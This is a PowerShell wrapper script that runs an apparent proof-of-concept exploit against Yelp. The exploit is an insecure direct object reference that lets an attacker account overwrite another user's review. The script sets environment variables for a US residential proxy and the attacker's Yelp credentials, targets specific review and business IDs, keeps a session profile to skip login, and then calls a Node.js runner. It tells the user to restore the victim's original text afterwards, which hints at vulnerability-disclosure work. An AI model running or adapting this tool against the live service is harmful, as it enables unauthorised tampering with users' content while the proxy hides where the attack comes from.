<#
  edit-cross-review-yelp — runner wrapper for the cross-account edit (STAGE=idor).

  Requires: Node >= 22, Chrome, a US residential proxy (Oxylabs-style), and a
  logged-in-able attacker account. Proxy/account values come from parameters or
  from PU_BASE / PW / EMAIL / PASS in the environment.

  Example:
    $env:PU_BASE="customer-resi_xxx-cc-us"; $env:PW="***"
    $env:EMAIL="attacker@example.com"; $env:PASS="***"
    .\run-idor.ps1 -ReviewEncid 09773aYTIbSk12Zt2sHnnQ -BizEncid cQdLIIzsExv9LF3s4s7Hzw -TextFile .\original.txt

  Keep the profile: the Yelp session cookie is session-only, the profile makes the
  next run skip login. Restore the victim's original text afterwards with the same
  call and the original rating.
#>
param(
  [Parameter(Mandatory = $true)][string]$ReviewEncid,
  [Parameter(Mandatory = $true)][string]$BizEncid,
  [string]$Rating = "5",
  [string]$TextFile,
  [string]$Text = "Cross-account edit PoC.",
  [string]$Profile = "profiles\attacker",
  [string]$Headless = "1",
  [string]$City = "Dallas, TX"
)

$ErrorActionPreference = "Stop"
Set-Location $PSScriptRoot

foreach ($v in "PU_BASE", "PW", "EMAIL", "PASS") {
  if (-not (Get-Item "env:$v" -ErrorAction SilentlyContinue)) {
    throw "missing env $v (proxy base / proxy password / yelp email / yelp password)"
  }
}

if ($TextFile) {
  if (-not (Test-Path $TextFile)) { throw "text file not found: $TextFile" }
  $env:TEXT_FILE = (Resolve-Path $TextFile).Path
}

$env:STAGE = "idor"
$env:REVIEW_ENCID = $ReviewEncid
$env:BIZ_ENCID = $BizEncid
$env:RATING = $Rating
$env:PROFILE = $Profile
$env:HEADLESS = $Headless
$env:CITY = $City
if (-not $TextFile) { $env:TEXT = $Text }
$env:LOG = Join-Path $PSScriptRoot "runs\idor.log"

New-Item -ItemType Directory -Force -Path (Split-Path $env:LOG) | Out-Null

node --check runner\flow.js
if ($LASTEXITCODE -ne 0) { throw "flow.js syntax check failed" }

node runner\flow.js
